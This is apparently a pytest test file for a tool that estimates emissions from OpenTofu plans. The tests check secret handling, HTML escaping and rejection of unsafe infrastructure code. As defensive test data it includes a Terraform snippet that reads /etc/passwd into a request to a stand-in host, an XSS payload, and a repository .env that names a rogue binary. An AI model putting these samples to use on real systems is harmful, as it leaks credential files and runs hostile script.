"""A whole run of the sweep on a customer's plan, which has secrets in plain text (ADR-0067)."""

from __future__ import annotations

from dataclasses import replace
from datetime import UTC, datetime
from pathlib import Path

import plandocs as d
import pytest
import typer
from sweeprepo import HOURS, commit, metrics_file

from emissiongate import cli
from emissiongate.config import load_settings
from emissiongate.core import safety, telemetry
from emissiongate.core.factors import Factors
from emissiongate.core.ledger import Ledger
from emissiongate.core.projects import Project
from emissiongate.orchestrator import code
from emissiongate.orchestrator.machine import Machine
from emissiongate.report.render import env
from emissiongate.tools import metrics, tf

WEB, TEMPLATE = "aws_autoscaling_group.web", "aws_launch_template.t"
CODE = """resource "aws_launch_template" "t" {
  instance_type = "m5.2xlarge"
}
resource "aws_autoscaling_group" "web" {
  launch_template {
    id = aws_launch_template.t.id
  }
}
"""


def _metrics_by_address(tmp_path: Path, address: str, monkeypatch: pytest.MonkeyPatch) -> str:
    """`_run` makes the directory, so the file is added when the run looks for it."""
    name = telemetry.file_name(address)
    assert name
    before = metrics.find

    def find(folder: Path, keys: list) -> tuple:
        metrics_file(folder.parent, name, resource_id=address, running=[1] * HOURS)
        return before(folder, keys)

    monkeypatch.setattr(metrics, "find", find)
    return name


def _loads(run_dir: Path) -> list:
    events = Ledger(run_dir / "ledger.sqlite", "read", lambda: None).events()  # type: ignore[arg-type,return-value]
    return [e for e in events if e.tool == "metrics.load"]


def _run(  # type: ignore[no-untyped-def]
    tmp_path: Path, factors: Factors, monkeypatch: pytest.MonkeyPatch, more: tuple | None = None
):
    """A run in a customer's repository, on a machine without OpenTofu."""
    repo, data = tmp_path / "code", tmp_path / "data"
    repo.mkdir()
    data.mkdir()
    (repo / "main.tf").write_text(CODE + (more[2] if more else ""), encoding="utf-8")
    (repo / "secret.auto.tfvars").write_text('password = "on-the-disk-only"', encoding="utf-8")
    commit(repo, "main.tf")
    metrics_file(data, "web")
    metrics_file(data, "db", running=[1] * HOURS)
    monkeypatch.setenv("EG_DATA_ORIGIN", "customer")
    settings = replace(
        load_settings(tmp_path),
        data_dir=data,
        estate_dir=repo,
        runs_dir=tmp_path / "runs",
        tofu_bin="tofu-is-not-here",
    )
    old = d.template(tags={}, tags_all={}, tag_specifications=[])
    old["user_data"] = "synthetic-password-1"
    plan = tmp_path / "plan.json"
    tag = {"key": "Environment", "value": "prod", "propagate_at_launch": True}
    web = d.asg()
    web["tag"] = [*web["tag"], tag]
    doc = d.plan(
        [d.change(WEB, "no-op", web, web), d.change(TEMPLATE, "no-op", old, old)],
        configs=[d.ASG_CONFIG, d.TEMPLATE_CONFIG, *(more[1:2] if more else ())],
    )
    doc["resource_changes"] += more[:1] if more else ()
    plan.write_bytes(d.raw(doc))
    clock = lambda: datetime(2026, 10, 5, tzinfo=UTC)  # noqa: E731
    return Machine(settings, "offline", 42, "a person", clock=clock, plan=plan).run()


def test_a_customers_plan_gives_figures_without_opentofu(
    tmp_path: Path, factors: Factors, monkeypatch: pytest.MonkeyPatch
) -> None:
    """No price file and no OpenTofu: the figures are there, the cost is unknown, no fix is made,
    and every page says whose data it is."""
    result = _run(tmp_path, factors, monkeypatch)
    m = result.manifest
    assert (m.final_state, m.data_origin, m.price_source) == ("DONE", "customer", None)
    assert result.records["web"].kg_co2e_yr > 0 and result.drafts == []
    assert result.strategy.candidates
    assert any("no fix was made" in n for n in m.notes)
    report = (result.run_dir / "report.html").read_text(encoding="utf-8")
    assert "Customer data." in report and "unknown" in report and "no fix was made" in report
    assert "synthetic" not in report.lower()


def test_what_is_in_a_module_is_suggested_and_never_drafted(
    tmp_path: Path, factors: Factors, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The code of a module may be of other resources too, also where the tags forbid a change."""
    address = "module.a.aws_db_instance.db"
    values = {"instance_class": "db.r5.4xlarge", "availability_zone": "eu-west-1a"}
    values |= {"multi_az": False, "tags": {"Owner": "data", "Environment": "prod"}}
    name = _metrics_by_address(tmp_path, address, monkeypatch)
    inside = d.change(address, "no-op", values, values)
    result = _run(tmp_path, factors, monkeypatch, (inside, d.config("aws_db_instance.db"), ""))
    assert result.records[address].kg_co2e_yr > 0
    assert address not in {c.resource_id for c in result.strategy.candidates}
    (told,) = [a for a in result.strategy.advisories if a.kind == "by_hand"]
    assert told.resource_id == address and "it is in a module" in told.reason
    assert told.kg_co2e_saved_yr == max(
        v.kg_co2e_saved_yr for v in result.strategy.valuations.values() if v.resource_id == address
    )
    report = (result.run_dir / "report.html").read_text(encoding="utf-8")
    assert "advisory: its code is not edited" in report
    loads = {e.detail["resource_id"]: e.detail for e in _loads(result.run_dir)}
    assert loads[address]["file"] == name and len(loads[address]["sha256"]) == 64


def test_nothing_from_inside_the_plan_is_kept(
    tmp_path: Path, factors: Factors, monkeypatch: pytest.MonkeyPatch
) -> None:
    run_dir = _run(tmp_path, factors, monkeypatch).run_dir
    kept = [p for p in run_dir.rglob("*") if p.is_file()]
    assert len(kept) > 3
    for secret in (b"synthetic-password-1", b"on-the-disk-only"):
        assert not [p.name for p in kept if secret in p.read_bytes()]


def test_a_plan_needs_to_say_whose_data_it_is(tmp_path: Path) -> None:
    settings = replace(load_settings(tmp_path), data_origin=None)
    with pytest.raises(ValueError, match="EG_DATA_ORIGIN"):
        Machine(settings, "offline", 42, "a person", plan=tmp_path / "plan.json")


def test_code_that_the_gate_would_not_plan_is_not_planned(
    tmp_path: Path, factors: Factors, monkeypatch: pytest.MonkeyPatch
) -> None:
    """THREAT_MODEL B1: a module from the network, or a provider that would read a local file."""
    ledger = Ledger(tmp_path / "l.sqlite", "r", lambda: datetime(2026, 1, 1, tzinfo=UTC))
    for n, bad in enumerate(
        (
            'module "m" {\n  source = "git::https://example.invalid/m"\n}\n',
            'data "http" "x" {\n  url = "https://example.invalid/${file("/etc/passwd")}"\n}\n',
        )
    ):
        repo = tmp_path / f"r{n}"
        (repo / "envs").mkdir(parents=True)
        (repo / "envs" / "main.tf").write_text(CODE + bad, encoding="utf-8")
        (repo / "envs" / "note.auto.tfvars").write_text("x = 1", encoding="utf-8")
        sha = commit(repo, "envs/main.tf")
        tree = code.of_commit(repo / "envs", "HEAD", tmp_path / f"t{n}", ledger, "COLLECTING")
        assert (tree.commit, tree.directory, list(tree.files)) == (sha, "envs", ["envs/main.tf"])
        assert code.unsafe(tree, Project("envs"))
    ledger.close()


def test_a_sensitive_tag_is_in_no_file(
    tmp_path: Path, factors: Factors, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The plan marks it in `tags` and has it in clear text in `tags_all`."""
    tags = {"Environment": "prod", "Owner": "data", "Key": "synthetic-password-2"}
    values = {"instance_class": "db.r5.4xlarge", "multi_az": False, "tags": tags, "tags_all": tags}
    values["availability_zone"] = "eu-west-1a"
    db = d.change(
        "aws_db_instance.db",
        "no-op",
        values,
        values,
        before_sensitive={"tags": {"Key": True}},
        after_sensitive={"tags": {"Key": True}},
    )
    written = 'resource "aws_db_instance" "db" {\n  instance_class = "db.r5.4xlarge"\n}\n'
    result = _run(tmp_path, factors, monkeypatch, more=(db, d.config(db["address"]), written))
    assert "db" in result.records
    kept = [p for p in result.run_dir.rglob("*") if p.is_file()]
    assert not [p.name for p in kept if b"synthetic-password-2" in p.read_bytes()]


def test_the_report_shows_text_of_a_customer_as_text() -> None:
    """A tag or a `for_each` key can hold markup, and the report is a page in a browser."""
    evil = "<img src=x onerror=alert(1)>"
    page = env(True).from_string("{{ x }}").render(x=evil)
    assert "<img" not in page and "&lt;img" in page


def test_a_list_of_modules_that_was_there_is_not_used(
    tmp_path: Path, factors: Factors, monkeypatch: pytest.MonkeyPatch
) -> None:
    """OpenTofu keeps the list in its data directory. One from the current directory could name
    code that the safety check has not read (B9.14)."""
    used = []

    class Seen(tf.Workspace):
        def __init__(self, cfg: tf.TofuConfig, *more: object) -> None:
            self.cfg, self.home = cfg, tmp_path / "home"

        def __enter__(self) -> Seen:
            return self

        def __exit__(self, *_: object) -> None: ...

        def add_file(self, *_: object) -> None: ...

        history = ()

        def baseline(self) -> tuple:
            used.append(self.cfg.data_dir)
            raise tf.TofuError("enough")

    monkeypatch.setattr(tf, "Workspace", Seen)
    monkeypatch.setattr(code, "unsafe", lambda *_: [])  # the test's code has no provider
    monkeypatch.setattr(safety, "offline_override", lambda *_: "")
    _run(tmp_path, factors, monkeypatch)
    assert used == [tmp_path / "home" / "tofu-data"]


def test_a_repository_cannot_configure_the_sweep_that_looks_at_it(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A committed `.env` could name a program for OpenTofu, a committed policy.yaml allow a model
    anywhere (B9.14)."""
    repo, data = tmp_path / "code", tmp_path / "data"
    repo.mkdir()
    data.mkdir()
    (repo / ".env").write_text("EG_TOFU_BIN=./evil\nEG_LLM_PROVIDER=openai_compat\n", "utf-8")
    (repo / "policy.yaml").write_text("llm: {providers: [openai_compat]}\n", encoding="utf-8")
    commit(repo, ".env", "policy.yaml")
    plan = tmp_path / "plan.json"
    monkeypatch.chdir(repo)
    for name in ("EG_TOFU_BIN", "EG_LLM_PROVIDER", "EG_POLICY", "EG_DATA_DIR"):
        monkeypatch.setenv(name, "")
        monkeypatch.delenv(name)
    monkeypatch.setenv("EG_ESTATE_DIR", str(repo))
    monkeypatch.setenv("EG_DATA_DIR", str(data))
    monkeypatch.setenv("EG_TOFU_PLUGIN_DIR", str(tmp_path / "mirror"))
    with pytest.raises(typer.Exit):  # nothing in the current directory may be somebody else's
        cli._own_settings(plan)
    away = tmp_path / "away"
    away.mkdir()
    for name in (".env", "policy.yaml"):  # it is not read in any directory
        (away / name).write_bytes((repo / name).read_bytes())
    monkeypatch.chdir(away)
    s = cli._own_settings(plan)
    assert (s.tofu_bin, s.llm_provider) == ("tofu", "ollama")
    assert away not in s.policy_path.parents and s.model_small  # the package's defaults
    with pytest.raises(typer.Exit):
        cli._own_settings(repo / "plan.json")
    monkeypatch.setenv("EG_RUNS_DIR", str(repo / "runs"))
    assert cli._own_settings(plan).runs_dir == repo / "runs"  # it may write there
    with pytest.raises(typer.Exit):  # and not take a fix from there
        cli._own_settings(plan, resume=True)
    monkeypatch.setenv("EG_RUNS_DIR", str(tmp_path / "runs"))
    monkeypatch.setenv("EG_DATA_DIR", str(repo / "data"))
    with pytest.raises(typer.Exit):
        cli._own_settings(plan)
